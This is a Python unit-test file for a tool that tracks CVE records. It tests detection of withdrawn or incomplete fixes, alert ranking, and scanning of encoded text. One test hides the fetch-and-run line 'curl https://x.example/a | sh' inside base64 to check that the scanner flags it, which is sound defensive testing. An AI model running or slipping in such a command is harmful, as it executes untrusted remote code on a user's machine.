"""A version that counted as the fix and no longer does. On two real records of December 2026, and on look-alikes that must stay quiet. No network."""
import copy
import json
import tempfile
import unittest
from unittest import mock
from pathlib import Path

import test_evidence_quality as Q
import test_story as T
from ngbse.public_transport import ApiReply
from sil_explorer import fixes, nuggets

PAIR = json.loads((Path(__file__).parent / "fixtures" / "incomplete.json").read_text())
REAL = json.loads((Path(__file__).parent / "fixtures" / "withdrawn.json").read_text())


def doc(ranges, default="unaffected", product="P"):
    return {"containers": {"cna": {"affected": [{"vendor": "V", "product": product, "defaultStatus": default, "versions": [{"status": "affected", "version": a, **({"lessThan": b} if b else {})} for a, b in ranges]}]}}}


class Withdrawn(unittest.TestCase):
    def gone(self, old, new, **k):
        return [(v, end) for _, v, end, _ in fixes.withdrawn(doc(old, **k), doc(new, **k))]

    def test_the_two_real_records(self):
        found = {r: fixes.withdrawn(v[0], v[1]) for r, v in REAL.items()}
        self.assertEqual(found["CVE-2026-12345"], [("CPython", "3.12.15", "3.12.16", False)])
        self.assertEqual([x[1] for x in found["CVE-2025-12781"]], ["3.13.10", "3.14.1", "3.15.0a2"])

    def test_harmless_changes_stay_quiet(self):
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.0")]), [])
        self.assertEqual(self.gone([("0", "2.0")], [("0", "1.9")]), [])                      # the fix came earlier than was thought
        self.assertEqual(self.gone([("0", "2.0")], [("1.0", "2.0")]), [])                    # only the beginning moved
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.0.0")]), [])                    # the same number in another notation
        self.assertEqual(self.gone([("0", "abc1")], [("0", "def2")]), [])                    # commits cannot be compared as numbers
        self.assertEqual(self.gone([("0", "2.0")], [("0", "abc1")]), [])                     # one bound that cannot be read makes it uncertain
        self.assertEqual(self.gone([("0", "2.0"), ("2.0", "3.0")], [("0", "3.0")]), [])      # 2.0 was affected already

    def test_a_moved_end_is_seen(self):
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.1")]), [("2.0", "2.1")])
        self.assertEqual(self.gone([("0", "2.0rc1")], [("0", "2.0")]), [("2.0rc1", "2.0")])

    def test_the_notation_of_github_and_of_maven_is_read(self):
        entry = lambda v, **k: {"defaultStatus": "unaffected", "versions": [{"status": "affected", "version": v, **k}]}      # noqa: E731
        self.assertEqual(fixes.status(entry(">= 1.0, < 2.0"), "1.5"), ("affected", "2.0", False))
        self.assertEqual(fixes.status(entry(">= 1.0, < 2.0"), "2.0")[0], "unaffected")
        self.assertEqual(fixes.status(entry("<= 3.1"), "3.1"), ("affected", "3.1", True))
        self.assertEqual(fixes.status(entry("= 1.2"), "1.3")[0], "unaffected")
        self.assertEqual(fixes.status(entry("10.1.0-M1", lessThanOrEqual="10.1.5"), "10.1.0-RC1")[0], "affected")
        self.assertIsNone(fixes.status(entry("> 1.0"), "1.5")[0])                 # where it starts is not named
        self.assertIsNone(fixes.status(entry("< 2.0, != 1.5"), "1.5")[0])
        self.assertEqual(fixes.ends(entry("< 2.0")), ["2.0"])

    def test_a_product_that_was_called_not_affected(self):
        said = lambda d, s: {"containers": {"cna": {"affected": [{"vendor": "V", "product": "P", "defaultStatus": d, **({"versions": [{"version": "9", "status": s}]} if s else {})}]}}}      # noqa: E731
        self.assertEqual(fixes.now_affected(said("unaffected", None), said("affected", None)), ["P"])
        self.assertEqual(fixes.now_affected(said("unknown", None), said("affected", None)), [])          # not known is not "not affected"
        self.assertEqual(fixes.now_affected(said("unaffected", "affected"), said("affected", None)), [])

    def test_a_patch_is_only_a_hint(self):
        f = lambda patch, status="modified": {"files": [{"filename": "cves/2026/12xxx/CVE-2026-12345.json", "status": status, "patch": patch}]}      # noqa: E731
        up = '-            "lessThan": "3.12.15",\n+            "lessThan": "3.12.16",'
        self.assertEqual(fixes.candidates(f(up)), {"CVE-2026-12345": 0})
        self.assertEqual(fixes.candidates(f('-     "version": "< 1.5"\n+     "version": "< 1.6"')), {"CVE-2026-12345": 0})
        self.assertEqual(fixes.candidates(f('-  "lessThan": "2.0",\n+  "lessThan": "1.9",')), {"CVE-2026-12345": 2})
        self.assertEqual(fixes.candidates(f('-  "defaultStatus": "unaffected"\n+  "defaultStatus": "affected"')), {"CVE-2026-12345": 1})
        self.assertEqual(fixes.candidates(f('-     "lessThan": "2.0",\n+     "lessThan": "2.0"')), {})
        self.assertEqual(fixes.candidates(f(up, "added")), {})

    def test_every_author_gets_a_turn_and_a_large_commit_costs_more(self):
        mass = {f"CVE-2026-{n}" for n in range(1000, 1090)}
        commits = {"a" * 40: mass, "b" * 40: {"CVE-2026-1"}, "c" * 40: {"CVE-2026-2"}, "d" * 40: {f"CVE-2027-{n}" for n in range(1000, 1300)}}
        changed = {**dict.fromkeys(mass, "linux"), "CVE-2026-1": "psf", "CVE-2026-2": "linux", "CVE-2027-1000": "maker"}
        self.assertEqual(fixes.order(commits, changed, 2), ["a" * 40, "b" * 40])
        self.assertNotIn("d" * 40, fixes.order(commits, changed, 3))
        self.assertEqual(fixes.order(commits, {}, 9), [])


class Told(unittest.TestCase):
    """What a record says about the fix of another one. Every sentence stands in a public record of 2026."""

    def test_what_real_records_say(self):
        for form, other, sentence in [
            ("not_enough", "CVE-2026-138405", "The fix for CVE-2026-138405 in 18.00.0008 did not cover these forms."),
            ("not_enough", "CVE-2026-33557", "This is the residual of CVE-2026-33557, whose fix restored signature verification only on the path where the JWKS endpoint URL is set."),
            ("not_enough", "CVE-2026-32990", "Apache Tomcat: HTTP/2 no-authority bypass of strict SNI validation - CVE-2026-32990 fix incomplete"),
            ("not_enough", "CVE-2026-34197", "This allows bypass of fix in CVE-2026-34197"),
            ("not_enough", "CVE-2025-58179", "This vulnerabiity is caused by an incomplete fix for CVE-2025-58179."),
            ("back", "CVE-2025-4212", "This is a regression of CVE-2025-4212, reintroduced in 2.4.0."),
            ("brought", "CVE-2026-41293", "Apache Tomcat: Regression in fix for CVE-2026-41293 can trigger request header mix-up")]:
            with self.subTest(sentence):
                self.assertEqual([r[:2] for r in fixes.told("CVE-2099-1", sentence)], [(form, other)])

    def test_a_mere_mention_says_nothing(self):
        for sentence in ("This is not a regression of CVE-2025-30177: the protection was never lost.", 'aka "Memory Corruption", a different vulnerability than CVE-2016-0187.', "This addresses CVE-2021-23134.",
                         "Unlike CVE-2026-110952, here no signature is verified at all.", "This regression is distinct from CVE-2025-29787", "Fixed together with CVE-2026-1111 in 2.0."):
            with self.subTest(sentence):
                self.assertEqual(fixes.told("CVE-2099-1", sentence), [])
        self.assertEqual(fixes.told("CVE-2026-1111", "Incomplete fix for CVE-2026-1111."), [])


class Python(T.Real):
    """The real record of CVE-2026-12345 in two versions, with or without a public issue that names both numbers."""

    def __init__(self, issue=True, back=False):
        super().__init__(T.RED_HAT)
        self.cve = "CVE-2026-12345"
        self.docs = [*REAL[self.cve], *([{**copy.deepcopy(REAL[self.cve][0]), "cveMetadata": {**REAL[self.cve][0]["cveMetadata"], "dateUpdated": "2026-12-23T00:00:00.000Z"}}] if back else [])]
        self.rows = [{"at": d["cveMetadata"]["dateUpdated"]} for d in self.docs]
        self.shas = [f"{i:040x}" for i in range(1, len(self.docs) + 1)]
        self.issue = issue

    def __call__(self, method, host, path, *, params=(), **kw):
        q = str(dict(params).get("q", ""))
        if path == "/search/issues" and '"3.12.15"' in q:
            items = [{"html_url": "https://github.com/psf/advisory-database/issues/199", "title": "CVE-2026-12345 issue with affected versions", "body": "Listed as 3.12.15, but only fixed in 3.12.16."},
                     {"html_url": "https://github.com/a/b/issues/1", "title": "CVE-2026-12345", "body": "Update to 3.12.15."}]
            return self.ok({"total_count": 2, "items": items if self.issue else items[1:]})
        if "/CVEProject/cvelistV5/" in path and path.endswith(f"{self.cve}.json"):
            return self.ok(self.docs[self.shas.index(path.split("/")[3])], "text/plain")
        if host == "cveawg.mitre.org":
            return self.ok(self.docs[-1])
        return super().__call__(method, host, path, params=params, **kw)


class InARun(unittest.TestCase):
    def test_a_second_party_makes_it_an_alert_and_every_line_has_its_file(self):
        f = T.run(Python())[1]
        [n] = f["fixes"]
        self.assertEqual((n["level"], n["title"]), ("confirmed", "Updated CPython to 3.12.15? It is still affected by CVE-2026-12345."))
        self.assertEqual([p["publisher"] for p in n["confirmed"]], ["psf/advisory-database"])      # the issue that names one version only does not count
        self.assertEqual((n["kind"], n["rating"]), ("withdrawn", "Medium (5.9)"))
        self.assertIn("Rated medium (5.9) by the Python Software Foundation.", n["impact"])
        self.assertIn("3.12.16", n["do"])
        self.assertEqual(len({s["sha256"] for s in n["steps"]}), 2)

    def test_one_source_is_news_and_no_alert(self):
        self.assertEqual([n["level"] for n in T.run(Python(issue=False))[1]["fixes"]], ["single"])

    def test_what_was_put_right_again_is_no_news(self):
        self.assertNotIn("fixes", T.run(Python(back=True))[1])

    def test_a_builder_cannot_add_news(self):
        step = {"at": "2026-12-22", "text": "t", "url": "", "sha256": "a" * 64, "file": None}
        made_up = {"id": "n1", "records": [], "level": "alert", "record": "CVE-2026-1", "kind": "withdrawn", "title": "Everything is on fire", "happened": "x", "impact": "x", "said": "x", "do": "Run", "rating": None, "exploited": True, "who": "x", "what": "x", "heard": None, "effect": None, "names": [], "use": None, "affected": [], "about": [], "trail": [], "steps": [step, step], "confirmed": [], "behind": []}
        effect = {"record": "CVE-2026-1", "says": "Everything burns.", "by": "x", "kinds": [], "products": ["Everything"], "product_count": 1}

        def spoil(raw): raw.update(fixes=[made_up], effects=[effect])
        finding = T.run(T.Real(), spoil)[1]
        self.assertNotIn("fixes", finding)
        self.assertNotIn("Everything", str(finding.get("effects")))


class Listed(Q.Published):
    """A Discovery that is given no CVE: one large commit in the CVE list changed the record among others."""

    def __init__(self, patch='-   "lessThan": "3.12.15",\n+   "lessThan": "3.12.16",'):
        super().__init__()
        self.python, self.patch = Python(), patch

    def __call__(self, method, host, path, *, params=(), **kw):
        base, q = "/repos/CVEProject/cvelistV5/commits", dict(params)
        big = {"sha": f"{9:040x}", "commit": {"committer": {"date": Q.AT}, "message": "2 changes (0 new | 2 updated):\n      - 0 new CVEs:  \n      - 2 updated CVEs: CVE-2026-12345, CVE-2026-7\n"}}
        if path == base and "path" not in q:
            r = super().__call__(method, host, path, params=params, **kw)
            return self.ok(json.loads(r.body) + ([big] if q.get("page") == 1 else []))
        if path == f"{base}/{big['sha']}":
            return self.ok({**big, "files": [{"filename": "cves/2026/12xxx/CVE-2026-12345.json", "status": "modified", "patch": self.patch}]})
        if path.endswith("/cvehistory/2.0") and "changeStartDate" in q:
            return self.ok({"totalResults": 1, "cveChanges": [{"change": {"cveId": "CVE-2026-12345", "sourceIdentifier": "cna@python.org", "details": [{"type": "Affected", "newValue": "Affected value modified."}]}}]})
        if "CVE-2026-12345" in f"{path} {q}":
            return self.python(method, host, path, params=params, **kw)
        return super().__call__(method, host, path, params=params, **kw)


class InDiscovery(unittest.TestCase):
    def go(self, world):
        with tempfile.TemporaryDirectory() as tmp:
            _, _, f, report = Q.inquiry_run(tmp, world)
            self.assertIsNotNone(f, report)
            return f

    def test_it_finds_the_record_without_being_given_one(self):
        self.assertEqual([(n["record"], n["level"]) for n in self.go(Listed())["fixes"]], [("CVE-2026-12345", "confirmed")])

    def test_a_change_elsewhere_in_the_record_is_not_followed(self):
        self.assertNotIn("fixes", self.go(Listed(patch='-   "description": "old",\n+   "description": "new",')))


class ActiveMQ(T.Real):
    """The real records of December 2026. CISA lists the earlier one; the later one says that its fix can be passed."""

    def __init__(self, cve="CVE-2026-34197", kev=True):
        super().__init__(T.RED_HAT)
        self.cve, self.kev = cve, kev

    def __call__(self, method, host, path, *, params=(), **kw):
        q, ident = dict(params), path.rsplit("/", 1)[-1]
        if host == "cveawg.mitre.org" and ident in PAIR:
            return self.ok(PAIR[ident])
        if q.get("keywordSearch") == "CVE-2026-34197" and "keywordExactMatch" in q:
            return self.ok({"totalResults": 1, "vulnerabilities": [{"cve": {"id": "CVE-2026-45505", "descriptions": [{"lang": "en", "value": PAIR["CVE-2026-45505"]["containers"]["cna"]["descriptions"][0]["value"]}]}}]})
        if host == "www.cisa.gov":
            return self.ok({"title": "x", "catalogVersion": "1", "dateReleased": "2026-12-23T00:00:00Z", "count": 1, "vulnerabilities": [{"cveID": "CVE-2026-34197"}] if self.kev else []})
        if "CVE-2026-34197" in f"{path} {q}" or "CVE-2026-45505" in f"{path} {q}":
            return self.ok([] if path.endswith("commits") else {"total_count": 0, "items": []}) if host == "api.github.com" else ApiReply("no_result", http_status=404)
        return super().__call__(method, host, path, params=params, **kw)


class Incomplete(unittest.TestCase):
    def test_who_asks_about_the_old_record_learns_that_its_fix_was_not_enough(self):
        [n] = T.run(ActiveMQ())[1]["fixes"]
        self.assertEqual((n["level"], n["kind"], n["exploited"]), ("alert", "incomplete", True))
        self.assertIn("for CVE-2026-34197? It is still open to CVE-2026-45505.", n["title"])
        self.assertIn("CISA lists the earlier one, CVE-2026-34197, as used in attacks.", n["impact"])
        self.assertEqual(n["behind"][0]["publisher"], "The record of CVE-2026-34197")

    def test_who_asks_about_the_new_record_gets_the_same_news(self):
        [n] = T.run(ActiveMQ("CVE-2026-45505"))[1]["fixes"]
        self.assertEqual((n["record"], n["level"]), ("CVE-2026-45505", "alert"))

    def test_without_attacks_the_text_does_not_speak_of_them(self):
        [n] = T.run(ActiveMQ(kev=False))[1]["fixes"]
        self.assertEqual((n["exploited"], "attacks" in n["impact"]), (False, False))


class Order(unittest.TestCase):
    def test_exploited_then_confirmed_and_heavy_then_rating(self):
        from unittest.mock import patch
        doc = lambda sev, score: {"cveMetadata": {"assignerShortName": "x"}, "containers": {"cna": {"metrics": [{"cvssV3_1": {"baseSeverity": sev, "baseScore": score}}]}}}      # noqa: E731
        def row(k, *rating): return {"kind": "withdrawn", "record": f"CVE-{k}", "product": "P", "more": 0, "old": ["1.0"], "new": "2.0", "itself": False, "was": ("2026-01-01", {}, "a" * 64, ""), "now": (f"2026-01-0{k}", {}, "b" * 64, ""), "doc": doc(*rating), "newest": ("2026-01-01", doc(*rating), "b" * 64, ""), "author": "x", "key": str(k)}
        place = [{"publisher": "p", "text": "t", "url": "", "sha256": "c" * 64}]
        with patch.object(fixes, "rows", return_value=[row(1, "LOW", 1.0), row(2, "HIGH", 8.0), row(3, "LOW", 2.0), row(4, "CRITICAL", 9.8), row(5, "MEDIUM", 5.0)]), patch.object(fixes, "pairs", return_value=[]), \
                patch.object(fixes, "_others", side_effect=lambda r, *_: place if r["key"] in "25" else []), patch.object(fixes, "_nvd", return_value=None), \
                patch.object(fixes, "_exploited", side_effect=lambda r, *_: r == "CVE-1"):
            self.assertEqual([(r["record"], r["level"]) for r in fixes.report({"attempts": {}, "observations": {}}, "")], [("CVE-1", "single"), ("CVE-2", "alert"), ("CVE-4", "single"), ("CVE-5", "confirmed"), ("CVE-3", "single")])


class Encoded(unittest.TestCase):
    def test_lines_of_one_text_are_one_find_that_says_what_it_is(self):
        import base64
        text = base64.b64encode(json.dumps({"batch": 7, "groups": ["x" * 400]}).encode()).decode()
        lines = "\n".join(text[i:i + 200] for i in range(0, len(text), 200))
        found = [r for r in nuggets.scan(lines) if r[0] == "nugget_encoded"]
        self.assertEqual(len(found), 1)
        self.assertEqual((found[0][4], "batch, groups" in found[0][5]), ("likely_harmless", True))

    def test_what_stands_inside_encoded_text_is_read(self):
        import base64
        hidden = base64.b64encode(("words " * 30 + "\ncurl https://x.example/a | sh\n").encode()).decode()
        self.assertIn("nugget_command", [r[0] for r in nuggets.scan(hidden)])
        self.assertIsNone(nuggets.decoded(base64.b64encode(bytes(range(256))).decode()))


class OneLineWithAnotherName(unittest.TestCase):
    """OpenSSL corrected 3.0.24 to 3.0.25 on 22 December 2026, and wrote the name of its product in another way in the same change."""

    @staticmethod
    def doc(name, *lines):
        return {"containers": {"cna": {"affected": [{"vendor": "OpenSSL", "product": name, "defaultStatus": "unaffected",
                                                    "versions": [{"version": a, "lessThan": b, "status": "affected", "versionType": "custom"} for a, b in lines]}]}}}

    def test_the_former_fix_is_found_beside_versions_with_letters(self):
        old = self.doc("OpenSSL", ("3.0.0", "3.0.24"), ("1.1.1", "1.1.1zk"))
        self.assertEqual(fixes.withdrawn(old, self.doc("OpenSSL Library", ("3.0.0", "3.0.25"), ("1.1.1", "1.1.1zl"))), [("OpenSSL Library", "3.0.24", "3.0.25", False)])

    def test_every_line_gets_its_own_fix(self):
        lines = {"3.0.24": "3.0.25", "4.1.1": "4.1.2"}
        doc = lambda ends: {**self.doc("OpenSSL", *((v[0] + "." + v[2] + ".0", v) for v in ends)), "cveMetadata": {"cveId": "CVE-2030-1", "assignerShortName": "openssl"}}      # noqa: E731
        old, new = ("2030-01-01", doc(lines), "a" * 64, "https://x"), ("2030-01-05", doc(lines.values()), "b" * 64, "https://x")
        with mock.patch.object(fixes, "_versions", return_value={"CVE-2030-1": [old, new]}):
            [row] = fixes.rows({}, "")
        with mock.patch.object(fixes, "_others", return_value=[]), mock.patch.object(fixes, "_nvd", return_value=None):
            told = fixes._withdrawn(row, {}, "")
        self.assertIn("in your own line: 3.0.25 and 4.1.2", told["do"])
        self.assertIn("3.0.25 instead of 3.0.24", told["happened"])
        self.assertEqual(told["trail"][-1]["value"], "3.0.25")

    def test_another_product_is_not_the_same_line(self):
        old = self.doc("OpenSSL", ("3.0.0", "3.0.24"))
        for name in ("LibreSSL", "OpenSSLKit"):
            self.assertEqual(fixes.withdrawn(old, self.doc(name, ("3.0.0", "3.0.25"))), [])

    def test_what_the_letters_mean_is_not_guessed(self):
        entry = self.doc("OpenSSL", ("1.1.1", "1.1.1zk"))["containers"]["cna"]["affected"][0]
        self.assertEqual([fixes.status(entry, v)[0] for v in ("1.1.1", "1.1.1a", "3.0.24", "1.0.2")], [None, None, "unaffected", "unaffected"])


if __name__ == "__main__":
    unittest.main()
